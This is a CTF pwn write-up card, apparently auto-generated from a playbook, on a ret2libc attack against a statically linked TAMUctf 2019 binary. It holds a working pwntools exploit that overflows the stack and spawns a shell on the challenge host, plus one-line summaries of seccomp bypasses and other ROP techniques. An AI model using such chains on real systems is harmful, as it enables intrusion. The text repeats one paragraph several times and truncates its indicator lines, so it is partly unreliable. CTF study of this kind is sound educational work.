# CTF Pwn - Advanced ROP Techniques - ret2libc via Statically-Linked libc + Embedded /bin/sh String (TAMUctf 2019)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A24D22B8003F13C3`
> Repository: ljagiello/ctf-skills
> Original path: ctf-pwn/rop-advanced.md
> Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-advanced.md#double-stack-pivot-to-bss-via-leaveret-midnightflag-2026
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(pwn5): Argument is copied into a fixed-size buffer with a 3-character *display* limit — but the underlying gets() still reads the full line, yielding a stack overflow 17 bytes past the buffer. The overflow slot is too small for a multi-gadget ROP chain, and no obvious /bin/sh appears at predictable addresses. Because the binary is statically linked, system, exit, and an embedded "/bin/sh" string from the libc blob all live at fixed addresses — one ret2libc call fits in the overflow slot.

## Concept

(pwn5): Argument is copied into a fixed-size buffer with a 3-character *display* limit — but the underlying gets() still reads the full line, yielding a stack overflow 17 bytes past the buffer. The overflow slot is too small for a multi-gadget ROP chain, and no obvious /bin/sh appears at predictable addresses. Because the binary is statically linked, system, exit, and an embedded "/bin/sh" string from the libc blob all live at fixed addresses — one ret2libc call fits in the overflow slot.

## Objective

Apply the documented ret2libc via Statically-Linked libc + Embedded /bin/sh String (TAMUctf 2019) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently reproduced or executed in a challenge environment.

## Indicators

- (Eyeless): Small stack overflow (22 bytes past buffer) — enough to overwrite RBP + RIP but too small for a ROP chain. No libc leak available. Use two leave; ret pivots to relocate
- Double Stack Pivot to BSS via leave;ret (Midnightflag 2026)
- (Message Store): Rust binary where OOB color index reads memcpy from GOT, causing memcpy(stack, BUFFER, 0x1000) — a massive stack overflow. But from_utf8_lossy() validates the buff
- SROP with UTF-8 Payload Constraints (DiceCTF 2026)
- (Eyeless): Seccomp blocks execve, execveat, open, openat in 64-bit mode. Switch to 32-bit (IA-32e compatibility mode) where syscall numbers differ and the filter does not apply.
- RETF Architecture Switch for Seccomp Bypass (Midnightflag 2026)
- When to use: Writable .fini_array + arbitrary write primitive. When main() returns, entries called as function pointers. Works even with Full RELRO.
- fini array Hijack
- On older Linux kernels, vsyscall page is mapped at a fixed address (0xffffffffff600000-0xffffffffff601000) regardless of ASLR/PIE. Each vsyscall entry ends with ret, providing gadg
- Vsyscall ROP for PIE Bypass (Hack.lu 2015)
- Linux x32 ABI (32-bit pointers on 64-bit kernel) uses syscall numbers with bit 30 set (0x40000000). Most seccomp BPF filters only check the low 32 bits against known syscall number
- x32 ABI Syscall Number Aliasing for Seccomp Bypass (BCTF 2017)
- When seccomp blocks all output syscalls (write, sendto, writev), use a timing side-channel to exfiltrate flag data character-by-character: compare each byte against a guess, loop o
- Time-Based Blind Shellcode When write() Blocked (DEF CON 2017)
- Instead of identifying the remote libc version to find gadgets, leak a GOT entry (e.g., read@GOT), then read the machine code of that function to find a syscall instruction within
- JIT-ROP: Scan for syscall Byte in Leaked libc Function (Codegate 2018)
- Forge fake Elf64_Rela, Elf64_Sym, and dynstr entries in writable memory (BSS) to trick the dynamic linker into resolving an arbitrary libc function (e.g., system) without knowing t
- ret2dl resolve 64-bit (Codegate 2018)
- Challenge constrains every stack word written by the attacker to be a prime number (miller_rabin(val) must return true on each slot). Direct gadget addresses are almost never prime
- Prime-Only ROP via Goldbach Decomposition (PlaidCTF 2018)
- Classic stack pivots use leave; ret or xchg esp, eax; ret, but sometimes the only usable gadget has benign middle instructions. A gadget like pop ebp; add al, 0x89; pop esp; and al
- Imperfect-Gadget Stack Pivot (RITSEC 2018)
- Statically-linked binary has no PLT/GOT to hijack. However, _fini_array stores pointers called on exit(). Overwrite both entries so the first invocation runs do_overwrite (a gadget
- fini array Double-Entry Staged ROP (Insomnihack 2019)
- (pwn5): Argument is copied into a fixed-size buffer with a 3-character *display* limit — but the underlying gets() still reads the full line, yielding a stack overflow 17 bytes pas
- ret2libc via Statically-Linked libc + Embedded /bin/sh String (TAMUctf 2019)

## Tools

python, file, pwntools, objdump, sympy, netcat, gdb, checksec, strings

## Phases

### analysis: Recognize ret2libc via Statically-Linked libc + Embedded /bin/sh String (TAMUctf 2019)

(pwn5): Argument is copied into a fixed-size buffer with a 3-character *display* limit — but the underlying gets() still reads the full line, yielding a stack overflow 17 bytes past the buffer. The overflow slot is too small for a multi-gadget ROP chain, and no obvious /bin/sh appears at predictable addresses. Because the binary is statically linked, system, exit, and an embedded "/bin/sh" string from the libc blob all live at fixed addresses — one ret2libc call fits in the overflow slot.

### exploitation: ret2libc via Statically-Linked libc + Embedded /bin/sh String (TAMUctf 2019)

Apply the documented ret2libc via statically-linked libc + embedded /bin/sh string (tamuctf 2019) technique with challenge-specific parameters and inspect the result.

```python
from pwn import *

# Addresses resolved from the static binary itself:
#   (gdb) info address system  -> 0x0804ee30
#   (gdb) info address exit    -> 0x0804e330
#   0x080bc140: "/bin/sh"              (pulled from rodata / libc blob)

system  = 0x0804ee30
exit_a  = 0x0804e330
binsh   = 0x080bc140

# Overflow reaches saved EIP at cyclic offset 17 (cyclic -l on the crash)
payload  = cyclic(17)
payload += p32(system)   # ret -> system
payload += p32(exit_a)   # system's return addr -> exit (avoid SIGSEGV post-shell)
payload += p32(binsh)    # system's first arg

# Keep the process alive after the shell spawns by piping stdin:
# (python -c "..."; cat) | nc pwn.tamuctf.com 4325
io = remote('pwn.tamuctf.com', 4325)
io.sendline(payload)
io.interactive()
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-pwn/rop-advanced.md`
- Commit: `b616f89fcc3ffe8a40fbb086429a3db2a3df0b32`
- URL: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-advanced.md#double-stack-pivot-to-bss-via-leaveret-midnightflag-2026
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-advanced.md
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-advanced.md#srop-with-utf-8-payload-constraints-dicectf-2026
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-advanced.md#retf-architecture-switch-for-seccomp-bypass-midnightflag-2026
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-advanced.md#fini-array-hijack
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-advanced.md#vsyscall-rop-for-pie-bypass-hacklu-2015
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-advanced.md#x32-abi-syscall-number-aliasing-for-seccomp-bypass-bctf-2017
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-advanced.md#time-based-blind-shellcode-when-write-blocked-def-con-2017
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-advanced.md#jit-rop-scan-for-syscall-byte-in-leaked-libc-function-codegate-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-advanced.md#ret2dl-resolve-64-bit-codegate-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-advanced.md#prime-only-rop-via-goldbach-decomposition-plaidctf-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-advanced.md#imperfect-gadget-stack-pivot-ritsec-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-advanced.md#fini-array-double-entry-staged-rop-insomnihack-2019
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-advanced.md#ret2libc-via-statically-linked-libc-embedded-binsh-string-tamuctf-2019

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
